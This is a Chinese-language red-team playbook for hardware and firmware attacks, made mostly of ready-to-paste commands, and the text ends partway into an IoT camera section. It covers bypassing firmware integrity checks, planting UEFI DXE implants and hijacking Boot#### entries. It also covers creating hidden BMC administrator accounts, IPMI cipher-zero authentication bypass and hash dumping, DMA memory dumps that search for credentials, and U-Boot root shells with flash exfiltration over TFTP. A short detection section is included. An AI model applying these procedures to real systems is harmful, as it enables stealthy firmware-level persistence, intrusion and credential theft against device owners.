# 硬件与固件攻击作战卡
> 定位：拿到物理接触（哪怕只有一颗螺丝的权限）后，把固件层当"读取介质 + 持久化介质"用 —— 读 SPI/eMMC → 改启动链 → 植入固件，全程不依赖操作系统存活。
> 适用层：主板 UEFI/BIOS、BMC/IPMI、SPI NOR / eMMC / NAND、UART/JTAG/逻辑分析、网卡与 PCIe/USB 外设、IP 摄像头与家用路由器。
> 交付口径：命令可直接粘贴；每条标硬件依赖（免拆机 / 需拆机 / 需焊接 / 需编程器）；BadUSB 细节在 edge-social 卡，本卡只给固件层差异点。
> 每个手法的「前置 / 判据 / 失败特征」汇总在文末《判据速查表》，30 条一行一看。

---

## 一、固件提取与解包

### 1.1 外部接口：SPI flash
最通用路线是 SOIC-8 夹子 + CH341A，Linux 侧只认 [flashrom](https://github.com/flashrom/flashrom)。**先探测，再读两遍比对**——接触不良的坏 dump 是最常见的时间黑洞。
```bash
sudo flashrom -p ch341a_spi                                   # 探测：能看到型号/电压才算接触正常（需拆机，免焊接）
sudo flashrom -p ch341a_spi -c "W25Q128.V" -r dump_a.bin
sudo flashrom -p ch341a_spi -c "W25Q128.V" -r dump_b.bin
sha256sum dump_a.bin dump_b.bin && cmp dump_a.bin dump_b.bin && echo READ_OK
sudo flashrom -p ch341a_spi -c "W25Q128.V" -w mod.bin -v      # 写回；1.8V 芯片必须换 1.8V 适配器，3.3V 会烧片
```
板内（in-system）读，不拆焊，但要确认 SoC 没在跑、SPI 没被占用：
```bash
cat /proc/mtd                                                 # 已 root 的板子：先看 MTD 分区表
sudo flashrom -p internal -r /tmp/spi.bin
sudo dd if=/dev/mtd0 of=/tmp/mtd0.bin bs=64k status=progress  # coreutils
sudo flashrom -p ft2232_spi:type=232H -r dump.bin             # 接 FT2232H 到 flash 引脚
sudo flashrom -p linux_spi:dev=/dev/spidev0.0,spispeed=8000 -r dump.bin   # 树莓派/SBC
```

### 1.2 外部接口：eMMC / NAND
eMMC 有 boot0/boot1/user 三个区，**boot 区常放引导固件**，只 dd user 区等于没 dump 全。
```bash
mmc extcsd read /dev/mmcblk0 | egrep 'BOOT_PARTITION|BOOT_BUS|RPMB_SIZE|PARTITION_CONFIG'   # mmc-utils，上游 kernel.org
mmc bootpart enable 1 0 /dev/mmcblk0                          # 把 boot0 临时映射出来
sudo dd if=/dev/mmcblk0boot0 of=emmc-boot0.bin bs=512k status=progress
sudo dd if=/dev/mmcblk0      of=emmc-full.bin  bs=4M conv=noerror,sync status=progress
mmc rpmb read /dev/mmcblk0rpmb 0x0 0x100 rpmb.bin             # RPMB：防回滚计数器/密钥区
```
板外读 eMMC 走 eMMC 转 SD 适配器 / EasyJTAG / 专用座子（需焊接或 BGA 返修台）。并行/SPI NAND 用 [dumpflash](https://github.com/ohjeongwook/dumpflash) 或 `nanddump -o`（保留 OOB，否则 UBIFS 解不开）。

**判据**：`mmc extcsd read /dev/mmcblk0` 能打出 `PARTITION_CONFIG` 与 `BOOT_PARTITION_ENABLE`，且 boot0 / boot1 / user 三份 dump 的 `sha256sum` 互不相同、`dd` 实际字节数等于 `blockdev --getsize64` 报的容量。

### 1.3 固件包：官网下载 + 自动化解包
```bash
curl -sLO https://downloads.example.com/fw/FW_V1.2.3.bin && sha256sum FW_V1.2.3.bin | tee baseline.sha256
binwalk -Me firmware.bin            # -M 递归、-e 提取；先跑这个，10 秒决定后面路线
binwalk -Me -d 8 firmware.bin       # 深度 8
binwalk -A firmware.bin             # 只扫架构/文件系统签名
```
[binwalk](https://github.com/ReFirmLabs/binwalk) 遇厂商魔改签名就瞎，换 [unblob](https://github.com/onekey-sec/unblob)（handler 链递归 + JSON 报告）：
```bash
pipx install unblob && unblob firmware.bin -e out/ --report report.json
unblob --show-external-dependencies          # 缺 7z/lz4/jefferson 会漏提
```
全自动框架二选一：
```bash
git clone https://github.com/e-m-b-a/emba.git && cd emba          # EMBA：静态+动态一体，出 HTML 报告
sudo ./emba -f /cases/firmware.bin -l /cases/emba-log -p ./scan-profiles/default-scan.emba -t
sudo ./emba -f /cases/firmware.bin -l /cases/emba-emu -p ./scan-profiles/default-scan-emulation.emba

git clone https://github.com/fkie-cad/FACT_core.git && cd FACT_core   # FACT：带 Web 前端，适合多人共享/版本对比
sudo ./install/install.sh -d && ./start_all_installed_fact_components  # 开 http://localhost:5000 上传固件
```
要跑固件里的 httpd 才需要仿真：[FirmAE](https://github.com/pr0v3rbs/FirmAE) 比老 [firmadyne](https://github.com/firmadyne/firmadyne) 成功率高，[Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) 是一键封装。
```bash
git clone --recursive https://github.com/pr0v3rbs/FirmAE.git && cd FirmAE && sudo ./install.sh
sudo ./run.sh -a firmware.bin        # 全自动：解包→识别→仿真→给 IP
sudo ./run.sh -d firmware.bin -r     # 指定镜像 + 调试模式
```

**判据**：`binwalk -Me` 输出里出现 `Squashfs filesystem` / `JFFS2 filesystem` / `uImage header` 至少一条，且 `_firmware.bin.extracted/` 下出 `squashfs-root`；`unblob` 的 `report.json` 里 `unknown_chunks` 体积占比低于 10%。

### 1.4 文件系统：挂载、改、再打包
```bash
unsquashfs -s rootfs.squashfs                 # 先看版本/压缩算法，版本必须与 mksquashfs 匹配
unsquashfs -d rootfs rootfs.squashfs
git clone https://github.com/devttys0/sasquatch && cd sasquatch && ./build.sh   # 厂商改过 superblock 的用这个
./sasquatch -d rootfs rootfs.squashfs
# lz4/zstd/lzo 新版 squashfs 用 squashfs-tools-ng（https://github.com/AgentD/squashfs-tools-ng）
```
```bash
git clone https://github.com/sviehb/jefferson && pip install -r jefferson/requirements.txt   # JFFS2 提取
jefferson -d rootfs_jffs2 rootfs.jffs2
sudo modprobe mtdram total_size=131072 erase_size=128 && sudo modprobe mtdblock   # 真挂载（erase 64/128KiB 对齐芯片）
sudo dd if=rootfs.jffs2 of=/dev/mtdblock0 bs=1 status=progress && sudo mount -t jffs2 /dev/mtdblock0 /mnt/jffs2
mkfs.jffs2 -r rootfs/ -o new.jffs2 -e 0x20000 -s 2048 -p -n    # 回写：-e 擦除块 -s 页 -p 补齐 -n 不加 cleanmarker
```
```bash
mkfs.ubifs -r rootfs/ -m 2048 -e 126976 -c 2048 -o rootfs.ubifs   # -m 最小IO -e LEB -c 最大LEB数，必须与设备对齐
printf '[ubifs]\nmode=ubi\nimage=rootfs.ubifs\nvol_id=0\nvol_type=dynamic\nvol_name=rootfs\nvol_flags=autoresize\n' > ubinize.cfg
ubinize -o ubi.img -m 2048 -p 128KiB -s 512 -O 512 ubinize.cfg
pip install ubi_reader && ubireader_extract_images -o out ubi.img && ubireader_extract_files -o files ubi.img   # 反向提取
```
顺手拿硬编码凭据（后面 6.2 用得上）：
```bash
sudo mount -o loop,ro rootfs.ext4 /mnt/root
grep -rIn --binary-files=text -E '(password|passwd|secret|api_key|token)' /mnt/root/etc /mnt/root/usr/share 2>/dev/null | head -40
```

**判据**：`unsquashfs -d rootfs` 退出 0 且 `ls rootfs/bin rootfs/etc/init.d` 有内容、`ls -l rootfs/etc/passwd` 能列出文件；JFFS2/UBIFS 路线则是 `mount -t jffs2 /dev/mtdblock0 /mnt/jffs2` 返回 0 并 `ls /mnt/jffs2/etc`，或 `ubireader_extract_files` 产出 `out/files/etc/`。

### 1.5 重新打包 + 完整性校验绕过
```bash
git clone https://github.com/rampageX/firmware-mod-kit.git && cd firmware-mod-kit/src && ./configure && make && cd ..
./extract-firmware.sh /cases/fw.bin                  # 产物在 fmk/firmware.bin.extracted/
./build_firmware.sh /cases/fw.bin /cases/newfw.bin   # 重建整包，自动修 squashfs 布局/填充
./build_firmware.sh -keep-perms /cases/fw.bin /cases/newfw.bin
```
三类校验绕过，按命中率排序：
```bash
# (1) U-Boot uImage 头 CRC32：改完镜像重算 dcrc(偏移24)+hcrc(偏移4)
python3 - <<'PY'
import zlib,struct
p='newfw.bin'; d=bytearray(open(p,'rb').read())
struct.pack_into('>I',d,24, zlib.crc32(bytes(d[64:])) & 0xffffffff)
struct.pack_into('>I',d,4 , zlib.crc32(bytes(d[:4])+bytes(d[8:64])) & 0xffffffff)
open(p,'wb').write(d); print('crc fixed')
PY
mkimage -l newfw.bin                                  # 校验头是否有效（u-boot-tools）
# (2) 长度/大小字段：改大文件后 squashfs total_bytes 不匹配 → 用 FMK 重建，别手改
# (3) 签名/哈希校验落在用户态脚本 → 找校验点短路
grep -rInE 'md5sum|sha256sum|openssl dgst|verify_fw|check_signature' rootfs/etc rootfs/usr/sbin rootfs/usr/bin 2>/dev/null
printf '\xeb' | dd of=rootfs/usr/sbin/fwupgrade bs=1 seek=$((0x4a2c)) conv=notrunc   # 0x74->0xEB 无条件跳
```
Ghidra 里搜 `signature` 字符串 → 交叉引用 → `test al,al` 后紧跟的 `jz/jnz` 就是判定点。U-Boot 环境的校验开关比 patch 二进制稳（`verify=yes` → `setenv verify no; saveenv`，见 5.2）。

---

## 二、UEFI / BIOS

### 2.1 固件结构：卷 → 文件 → DXE 驱动
```bash
UEFIExtract firmware.bin all                 # 命令行批量解，产物 firmware.bin.dump/ 目录树（同 UEFITool 发行包）
pip install uefi_firmware && uefi-firmware-parser -b -e -o out firmware.bin   # 纯 Python，适合脚本化/找 NVRAM
python3 me_cleaner/me_cleaner.py -S -O out.bin dump.bin       # 裁 Intel ME（https://github.com/corna/me_cleaner）
```
阅读顺序决定能改什么：`Flash Descriptor` → `BIOS region` → `FV` → `FFS File (GUID+type)` → `Section (PE32/TE/UI)` → `DXE driver`。GUI 用 [UEFITool](https://github.com/LongSoft/UEFITool)，搜 `DXE driver`、看 File GUID。

**判据**：`UEFIExtract firmware.bin all` 生成的 `firmware.bin.dump/` 能展开到 `GUID` 目录且其中含 `PE32 section`；UEFITool 搜 `DXE driver` 至少命中 1 条并在右侧显示 File GUID。

### 2.2 安全检测：写保护与 Secure Boot 状态
```bash
sudo python3 chipsec_main.py -m common.bios_wp            # BIOS 区写保护（PRR/WP#）
sudo python3 chipsec_main.py -m common.secureboot.variables
sudo python3 chipsec_main.py -m common.spi_lock,common.spi_protection,common.smm,common.bios_smi
sudo python3 chipsec_main.py -m common.spi_desc           # flash 描述符各区域读/写权限
sudo python3 chipsec_util.py spi dump rom.bin             # 从运行系统直接抓整片 flash
sudo python3 chipsec_util.py uefi var-list                # NVRAM 全量：Boot####/SecureBoot/PK/KEK/db/dbx
```
怎么读结论：`bios_wp` 报写保护 = 只能靠物理编程器改；`spi_desc` 里 BIOS region write=1 = 运行期可刷；`SetupMode=1` 或 `PK` 为空 = Secure Boot 没启用。

### 2.3 植入点一：DXE 驱动
DXE 阶段跑在 ring -2，有全物理内存读写、可 `LocateProtocol` 拿磁盘/网络协议栈，能在 Windows 内核加载前改内存镜像——这是 CosmicStrand 那条路。
```bash
git clone https://github.com/tianocore/edk2.git --recursive && cd edk2
source edksetup.sh && make -C BaseTools
build -p MdeModulePkg/MdeModulePkg.dsc -m MyPkg/DrvHooks/DrvHooks.inf -a X64 -t GCC5
GenFfs -t DXE_DRIVER -g 9b2f1f01-1d47-4a2c-9c31-2b8c7e5f0011 -o DrvHooks.ffs -i Build/MdeModulePkg/DEBUG_GCC5/X64/DrvHooks.efi
UEFIReplace -o patched.bin dump.bin 9b2f1f01-1d47-4a2c-9c31-2b8c7e5f0011 DrvHooks.ffs   # 或 UEFITool GUI 右键 FV → Insert FFS
```
前提：卷级签名校验（Boot Guard / Secure Boot db）没生效，否则插进去的 FFS 被拒——先看 2.2 的 `bios_wp` 与 Boot Guard fuse。

**判据**：`UEFIReplace` 输出 `Replaced` 且退出码 0；重新 `UEFIExtract patched.bin all` 后在同一 FV 内按 GUID `9b2f1f01-1d47-4a2c-9c31-2b8c7e5f0011` 能搜到条目、其 Section 体积等于 `DrvHooks.ffs`。

### 2.4 植入点二：`Boot####` 变量劫持
```bash
bcdedit /enum firmware                                       # Windows：看现有启动项
bcdedit /copy {current} /d "WinRE-Update"
bcdedit /set {<新GUID>} path \EFI\Boot\payload.efi
bcdedit /set {bootmgr} timeout 1                             # 缩短人工可见窗口
efibootmgr -v                                                # Linux 等价（https://github.com/rhboot/efibootmgr）
efibootmgr -c -d /dev/nvme0n1 -p 1 -L "Upd" -l '\EFI\Boot\payload.efi'
efibootmgr -o 0001,0000                                      # 调 BootOrder
```
免 ESP 落地更隐蔽的路线：chipsec 直接写 NVRAM 变量 + `BootNext` 指向它。SMM 植入要先注 SMI handler 进 SMRAM，前置是 BIOS 区可写且 `SMM_BWP` 未启。

**判据**：`efibootmgr -v` 输出里新条目排在 `BootOrder` 首位、`path` 指向 `\EFI\Boot\payload.efi`；断电重启后 `bcdedit /enum firmware` 仍列出该项（NVRAM 没被固件回滚），`mountvol S: /S` 后 ESP 上能看到该 `.efi`。

### 2.5 持久化案例：三个思路拆到可执行
| 案例 | 落点 | 关键动作 |
| --- | --- | --- |
| CosmicStrand | SPI flash 里的 CSMCORE（CSM 兼容 DXE 驱动） | patch 该驱动，在 Windows 加载器阶段挂钩子，磁盘零文件 |
| ESPecter | ESP 分区 `bootmgfw.efi` + 未分配扇区备份 | 劫持引导管理器、关 DSE，OS 重装后副本自恢复 |
| BlackLotus（CVE-2022-21894） | 回滚的官方签名 bootmgfw + 自装 boot manager | 旧版 bootmgfw 未校验 `bcd` 选项 → 绕 Secure Boot → 挂自签引导链 |
共同点：**都改第一段可信代码，都不碰 OS 文件系统**，所以检测只能靠 2.7 那几项。

**判据**：`tpm2_pcrread sha256:4` 与同型号同固件版本的基线值不同（引导链被改），且 `bcdedit /enum firmware` 出现 `path` 不在 `\EFI\Microsoft\Boot\` 下的启动项、`esp-now.csv` 里 `.efi` 的 sha256 与 `esp-baseline.csv` 不符。

### 2.6 刷写：按可回滚性排序
```bash
sudo flashrom -p ch341a_spi -w patched.bin -v                  # 1) 物理编程器：最稳，可先全片备份（见 1.1）
sudo flashrom -p internal --ifd -i bios -w patched.bin         # 2) 运行期只写 BIOS 区，不碰 ME/GBE（需 bios_wp 未开）
sudo flashrom -p internal --noverify -w patched.bin            #    跳过回读校验，仅在容量/时序敏感时用
AFUWINx64.EXE patched.bin /P /B /N /X /ME /QUIET               # 3) AMI AFU（闭源）：/P 主镜像 /B 引导块 /N 不校验完整 /X 不校验ROM ID /ME 含ME
AFUDOS.EXE patched.bin /P /B /N /X /QUIET                      #    DOS 版，老平台兼容好
fptw64.exe -f patched.bin -bios                                #    Intel FPT（CSME 工具包），只刷 BIOS 区
```
刷坏的兜底：先找双 BIOS/恢复跳线（`BIOS_RCVR`、`AFUDOS /RECOVER`），否则靠 1.1 物理编程器 + 原厂完整镜像救砖。

**判据**：`flashrom -w patched.bin -v` 末尾打印 `VERIFIED`，或写完 `flashrom -r readback.bin` 后 `sha256sum readback.bin patched.bin` 两值一致；AFU 路线看输出里的 `Firmware verify OK`。

### 2.7 检测与对抗
```bash
mokutil --sb-state ; mokutil --list-enrolled | head            # Secure Boot 与已注册密钥
bcdedit /enum firmware | findstr /i "identifier path device"   # 异常：多出的 Boot####、指向非 \EFI\Microsoft 的 path
mountvol S: /S                                                 # 挂 ESP
powershell -c "Get-ChildItem S:\EFI -Recurse -Filter *.efi | Get-FileHash -Algorithm SHA256 | Export-Csv esp-now.csv"
diff esp-baseline.csv esp-now.csv                              # 文件名在、哈希变 = 引导器被换；多出 .efi = 新增加载器
tpm2_pcrread sha256:0,1,2,4,7                                  # https://github.com/tpm2-software/tpm2-tools
tpm2_eventlog /sys/kernel/security/tpm0/binary_bios_measurements | head -80   # 度量日志比对 PCR0/2/4/7
```

---

## 三、BMC / IPMI

### 3.1 默认凭据先试，别急着打洞
```bash
ipmitool -I lanplus -H 10.0.0.5 -U admin -P admin chassis status     # https://github.com/ipmitool/ipmitool
ipmitool -I lanplus -H 10.0.0.5 -U admin -P admin mc info            # 拿型号/固件版本
ipmitool -I lanplus -H 10.0.0.5 -U admin -P admin fru print
```
| 平台 | 用户名 | 口令 | 平台 | 用户名 | 口令 |
| --- | --- | --- | --- | --- | --- |
| Supermicro 老 | ADMIN / admin | ADMIN / admin | Lenovo/IBM IMM | USERID | PASSW0RD |
| Supermicro 新 | ADMIN | 机身贴纸随机串 | Fujitsu iRMC | admin | admin |
| Dell iDRAC | root | calvin | ASUS / Gigabyte | admin | admin |
| HPE iLO4 | Administrator | 标签随机串；老机 admin/admin | Huawei iBMC | Administrator | Admin@9000 |
| Inspur | admin | admin | Quanta/OpenBMC | root | 0penBmc |
| AMI MegaRAC | admin | admin | 通用 | ADMIN | ADMIN |

**判据**：`ipmitool -I lanplus -H $BMC -U <user> -P <pass> mc info` 返回 `Manufacturer Name` 与 `Firmware Revision` 两行，而不是 `Error: Unable to establish IPMI v2 / RMCP+ session` 或 `RAKP 2 message indicates an error`。

### 3.2 加账号：写进 BMC，跟 OS 无关
```bash
ipmitool -I lanplus -H $BMC -U admin -P admin user list                    # 找空槽位（通常 3-15）
ipmitool -I lanplus -H $BMC -U admin -P admin user set name 3 svc-upd
ipmitool -I lanplus -H $BMC -U admin -P admin user set password 3 'P@ssw0rd!2024'
ipmitool -I lanplus -H $BMC -U admin -P admin user priv 3 4 1              # 4=ADMINISTRATOR，1=enable
ipmitool -I lanplus -H $BMC -U admin -P admin channel setaccess 1 3 callin=on ipmi=on link=on privilege=4
```

**判据**：`user list` 第 3 槽位显示 `svc-upd`，`user priv 3` 返回 `Privilege Level : ADMINISTRATOR`，新开一个会话用 `svc-upd` 跑 `chassis status` 拿到 `Chassis Power is on`。

### 3.3 SOL：把 BMC 当串口跳板
```bash
ipmitool -I lanplus -H $BMC -U admin -P admin sol info
ipmitool -I lanplus -H $BMC -U admin -P admin sol set volatile-bit-rate 115.2 1
ipmitool -I lanplus -H $BMC -U admin -P admin sol activate      # 进 BIOS/GRUB/单用户，ssh 断了照样能操作
ipmitool -I lanplus -H $BMC -U admin -P admin sol deactivate
ipmitool -I lanplus -H $BMC -U admin -P admin chassis power cycle   # 会留日志，放最后
```

**判据**：`sol activate` 后串口刷出 BIOS/U-Boot/内核日志、敲回车得到 `login:` 提示符；`sol info` 里 `Enabled : true`、`Active : true`。

### 3.4 BMC 固件漏洞：三条真实可利用面
```bash
nmap -sU -p 623 --script ipmi-cipher-zero 10.0.0.0/24                      # IPMI 2.0 RMCP+ cipher 0 认证绕过
msfconsole -q -x 'use auxiliary/scanner/ipmi/ipmi_cipher_zero; set RHOSTS 10.0.0.0/24; run; exit'
msfconsole -q -x 'use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS 10.0.0.5; run; exit'   # 抓 RAKP 哈希离线爆破
ipmitool -I lanplus -C 0 -H $BMC -U ADMIN -P anything chassis status       # 仅打补丁的 ipmitool 允许 -C 0
ipmitool -I lanplus -H $BMC -U admin -P admin mc info | egrep -i 'firmware|manufacturer'   # 按版本筛 SuperMicro/iDRAC/iLO 历史 CVE
curl -sk https://$BMC/redfish/v1/Systems/1 | jq '.Status'                  # 不认证也能读 = Redfish 权限面没锁
curl -sk -u admin:admin https://$BMC/redfish/v1/Managers/1 | jq '.FirmwareVersion'
```
BMC 固件本体可改：拿厂商包 → `binwalk -Me` → 改 `/etc/passwd`、`/etc/shadow`、Web CGI → 用 HPM/Redfish 刷回（`ipmitool hpm upgrade`、`POST /redfish/v1/Managers/1/Actions/Manager.Reset`），等于硬件级后门。

**判据**：`nmap -sU -p 623 --script ipmi-cipher-zero` 对该 IP 输出 `VULNERABLE`（或 `ipmitool -C 0 -U anything` 返回 `Chassis Power is on`）；`ipmi_dumphashes` 抓到 `<ip> - RAKP-HASH: <user>:<hash>` 行；`curl -sk https://$BMC/redfish/v1/Systems/1` 不带凭据返回 200 + JSON。

### 3.5 批量扫描
```bash
nmap -sU -p 623 --script ipmi-version,ipmi-brute --script-args userdb=users.txt,passdb=pass.txt 10.0.0.0/24 -oA ipmi-scan
for ip in $(seq 1 254); do ipmitool -I lanplus -H 10.0.0.$ip -U admin -P admin -N 1 -R 1 mc info >/dev/null 2>&1 && echo "10.0.0.$ip IPMI"; done
ipmiutil discover -b 10.0.0.255                              # ipmiutil（上游 SourceForge，无 GitHub 主库）
ipmiutil getevt -N 10.0.0.5 -U admin -P admin -v
```

**判据**：`ipmi-scan.gnmap` 里出现 `623/open/udp` 行，`for` 循环打印出至少一条 `10.0.0.x IPMI`，`ipmiutil discover -b <bcast>` 输出含设备 IP 与 IPMI 版本号。

---

## 四、网卡 / PCIe / 外设

### 4.1 网卡固件
```bash
ethtool -i eth0                                                        # 驱动/固件版本（https://github.com/ethtool/ethtool）
lspci -vv -s 0000:03:00.0 | egrep -i 'firmware|capabilities|latency'   # pciutils
ethtool -e eth0 offset 0 length 0x1000 raw on > nic-eeprom-backup.bin  # 先全量备份 EEPROM
ethtool -E eth0 magic 0x<厂商magic> offset 0x100 value 0x41            # 单字节写（magic 随芯片变，格式错会变砖）
ethtool -f eth0 /lib/firmware/nic-fw.bin                               # 推固件（驱动需支持）
```
要点：NIC 固件跑在网卡自己的 SoC 上，**PXE/UEFI UNDI 会加载它**，改完能在 OS 之前拿到包；但校验多、工具闭源，优先级低于 DXE 植入。

**判据**：`ethtool -i eth0` 的 `firmware-version:` 从旧值变成目标值；`ethtool -e eth0 offset 0 length 0x1000 raw on` 回读的 sha256 与 `nic-eeprom-backup.bin` 不同；`dmesg | grep -i <驱动名>` 出现固件加载成功行。

### 4.2 PCIe / DMA：Thunderbolt 与 PCILeech
```bash
dmesg | grep -i -E 'iommu|DMAR|thunderbolt'
cat /sys/bus/thunderbolt/devices/domain0/security      # none/user/dponly/secure，none = 白给
boltctl list                                           # 已配对设备
```
硬件门槛先说清：PCILeech 需要 **FPGA 板（Screamer/LeetDMA 等 PCIe 直插）** 或 **USB3380-EVK**，纯软件不可达。
```bash
pcileech probe                                                          # https://github.com/ufrisk/pcileech
pcileech info
pcileech dump -min 0x0 -max 0x7fffffff -out mem.raw                     # 全物理内存（慢，先小范围）
pcileech search -s "SAM" -max 0x100000000 -out hits.txt                 # 搜 SAM/凭据特征
pcileech kmdload                                                        # 加载内核模块做细粒度读写
```
配套：[MemProcFS](https://github.com/ufrisk/MemProcFS) 把 dump 当盘挂载看进程/文件，FPGA 固件在 [pcileech-fpga](https://github.com/ufrisk/pcileech-fpga)。对抗：开 IOMMU + `security=secure` 能挡掉绝大多数 DMA 攻击。

**判据**：`pcileech probe` 打印出板卡/FPGA ID 与 PCIe 地址（如 `Card detected: ScreamerM2`），`pcileech info` 列出物理内存范围；`pcileech dump -min 0x0 -max 0x1000000 -out mem.raw` 产物前 4KiB 不是全 `FF`、`strings mem.raw | grep -m1 MZ` 有命中。

### 4.3 USB：只给与 BadUSB 不同的部分
```bash
lsusb -v -d 046d:c31c 2>/dev/null | egrep -i 'iSerial|bcdDevice|MaxPacketSize'   # 固件被改的痕迹：序列号/版本异常
udevadm info -a -n /dev/hidraw0 | egrep -i 'serial|vendor|product'
git clone https://github.com/greatscottgadgets/facedancer && pip install -e facedancer   # 设备侧仿真/fuzz
git clone https://github.com/greatscottgadgets/luna && pip install -e luna               # 协议分析/注入（需 LUNA 板）
apt install usbguard && usbguard generate-policy > rules.conf && systemctl restart usbguard   # 白名单拦截
```

**判据**：`lsusb -v -d <vid:pid>` 输出的 `iSerial` 为空或全 `0`、`bcdDevice` 落在该型号公开发布版本集合之外；`udevadm info -a -n /dev/hidraw0` 的 `serial` 与机壳标签不一致；`usbguard list-devices` 里该设备状态为 `block`。

### 4.4 键盘记录器与网口串接硬件
```bash
lsusb ; dmesg | tail -40 | egrep -i 'new .*device|hid-generic'   # USB 记录器：键盘 + 大容量存储同时出现
ethtool eth0 | egrep -i 'speed|duplex'                           # 内联 LAN tap：链路掉到 100M
arp -an | wc -l ; tcpdump -i eth0 -nn -e arp | head              # 多出一跳陌生 MAC 在中间转发
```
红队侧串接件用 [LAN Turtle](https://github.com/hak5/lanturtle-modules)，会引入额外 RTT 与 MAC，`traceroute`/`arpwatch` 一眼可见。

---

## 五、串口 / JTAG / 逻辑分析

### 5.1 UART 定位：万用表 + 试波特率
顺序：GND（与屏蔽壳/电容负极通）→ VCC（3.3V 常高）→ TX（上电瞬间跳变、空闲高）→ RX。4 针排针一般是 `VCC TX RX GND` 或 `GND RX TX VCC`。
```bash
dmesg | tail -5 ; ls -l /dev/ttyUSB* /dev/ttyACM*
picocom -b 115200 /dev/ttyUSB0        # 最小依赖（https://github.com/npat-efault/picocom）
minicom -D /dev/ttyUSB0 -b 115200 -8  # 老环境标配（https://github.com/Distrotech/minicom）
tio /dev/ttyUSB0 -b 115200            # 自动重连，适合反复重启的板子（https://github.com/tio/tio）
screen /dev/ttyUSB0 115200            # 系统自带，Ctrl-A K 退出
screen /dev/ttyUSB0 115200,cs8,-parenb,-cstopb,-crtscts   # 数据位/校验/流控不匹配时显式指定
for b in 9600 19200 38400 57600 115200 230400; do echo "== $b"; timeout 2 stty -F /dev/ttyUSB0 $b raw -echo; timeout 2 cat /dev/ttyUSB0 | strings | head -3; done
```
拿 U-Boot 提示符的常见手段：上电时狂按空格/回车、短接 flash CS 让启动失败、把 `bootdelay` 改大。

**判据**：`ls -l /dev/ttyUSB*` 有设备节点，上电瞬间 `cat /dev/ttyUSB0 | strings` 出可读 ASCII 引导日志（不是全乱码）、其中出现 `U-Boot` / `BootROM` / `login:` 之一，敲回车有响应。

### 5.2 U-Boot 交互：改 bootargs 拿 root shell
```text
U-Boot> printenv
U-Boot> setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock2 rw init=/bin/sh'
U-Boot> saveenv
U-Boot> boot
U-Boot> setenv bootargs 'console=ttyS0,115200 root=/dev/mmcblk0p2 ro single'   # 有 init 系统时走单用户
```
不落盘、掉电即恢复的做法：`setenv bootargs '... init=/bin/sh'` 后直接 `boot`，不 `saveenv`。U-Boot 自身就能读写 flash、把镜像外送：
```text
U-Boot> sf probe 0 ; sf read 0x80000000 0x0 0x1000000 ; md.b 0x80000000 0x40
U-Boot> setenv serverip 10.0.0.2 ; setenv ipaddr 10.0.0.3
U-Boot> tftpput 0x80000000 0x1000000 10.0.0.2:dump.bin
U-Boot> sf erase 0x0 0x1000000 ; sf write 0x80000000 0x0 0x1000000
U-Boot> mmc dev 0 ; mmc part ; mmc read 0x80000000 0x1000 0x2000
U-Boot> tftpboot 0x80000000 zImage ; bootz 0x80000000        # 引导自编内核，绕过原厂校验
```

**判据**：进系统后 `cat /proc/cmdline` 显示注入的 `init=/bin/sh`（或 `single`）、`id` 返回 `uid=0(root) gid=0(root)`；`tftpput` 路线看 `dump.bin` 落地后大小等于 `0x1000000` 且头部非全 `FF`。

### 5.3 JTAG：先找针脚，再连 OpenOCD
```bash
# JTAGulator 扫描（https://github.com/grandideastudio/jtagulator）；只有 Arduino 时用 JTAGenum
git clone https://github.com/cyphunk/JTAGenum && cd JTAGenum      # 接线后串口交互：jtag> s
openocd -f interface/ftdi/ft2232h.cfg -f target/mips_m4k.cfg -c "adapter speed 1000"   # https://github.com/openocd-org/openocd
openocd -f interface/jlink.cfg -f target/stm32f1x.cfg
telnet localhost 4444            # 另开 shell 连控制口
> reset halt ; flash probe 0 ; flash banks ; dump_image /cases/flash.bin 0x0 0x800000 ; mdw 0x0 32 ; reg ; resume
openocd -f interface/jlink.cfg -f target/stm32f1x.cfg \
  -c "init; reset halt; flash read_bank 0 /cases/flash.bin 0 0x100000; shutdown"   # 一条命令 dump
arm-none-eabi-gdb -ex 'target extended-remote /dev/ttyACM0' -ex 'monitor swdp_scan' -ex 'attach 1'   # Black Magic Probe（https://github.com/blackmagic-debug/blackmagic）
```

**判据**：telnet 4444 里 `scan_chain` / `flash banks` 返回 1 个 bank 及其地址范围（如 `0: stm32f1x.flash ... 0x00000000 - 0x00080000`），`reset halt` 后 `reg pc` 停在有效地址、`mdw 0x0 4` 不是全 `0xffffffff`。

### 5.4 逻辑分析：抓 SPI/I2C 时序，反推私有协议
```bash
sigrok-cli -d fx2lafw --config samplerate=24m --samples 20000000 --channels D0=CS,D1=CLK,D2=MOSI,D3=MISO -o spi-cap.sr
sigrok-cli -i spi-cap.sr -P spi:cs=D0:clk=D1:mosi=D2:miso=D3 -A spi=mosi-data | head -40   # 读 flash = 0x03+24bit 地址
sigrok-cli -i i2c-cap.sr -P i2c:sda=D0:scl=D1 -A i2c=data-read                              # EEPROM/传感器常存凭据
sigrok-cli -i uart-cap.sr -P uart:rx=D0:baudrate=115200 -A uart=rx-data                     # 省一台示波器
pulseview spi-cap.sr                                                                        # GUI 叠加解码器（https://github.com/sigrokproject/pulseview）
```
带故障注入的板子（电压毛刺绕校验，比改固件更无痕但门槛最高）：[chipwhisperer](https://github.com/newaetech/chipwhisperer)、[glasgow](https://github.com/glasgowembedded/glasgow)。

**判据**：`sigrok-cli -P spi:cs=D0:clk=D1:mosi=D2:miso=D3 -A spi=mosi-data` 解出的 MOSI 首字节为 `0x03` 或 `0x0B`（读命令）、紧随 3 字节为递增地址；I2C/UART 看 `-A i2c=data-read` / `-A uart=rx-data` 有非空行。

---

## 六、IoT 设备

### 6.1 摄像头：RTSP + ONVIF + 默认口令 + 已知 CVE
```bash
nmap -Pn -p 80,443,554,8000,8080,37777 --open 10.0.0.0/24 -oG cam-scan.txt
cameradar -t 10.0.0.0/24 --threads 200                         # 自动 RTSP 路径字典 + 默认口令（https://github.com/Ullaakut/cameradar）
nmap -Pn -p 554 --script rtsp-url-brute 10.0.0.5               # 很多机器仍开匿名 DESCRIBE
ffplay -rtsp_transport tcp "rtsp://admin:pass@10.0.0.5:554/Streaming/Channels/101"
pip install onvif-zeep                                         # ONVIF 设备信息/媒体/PTZ
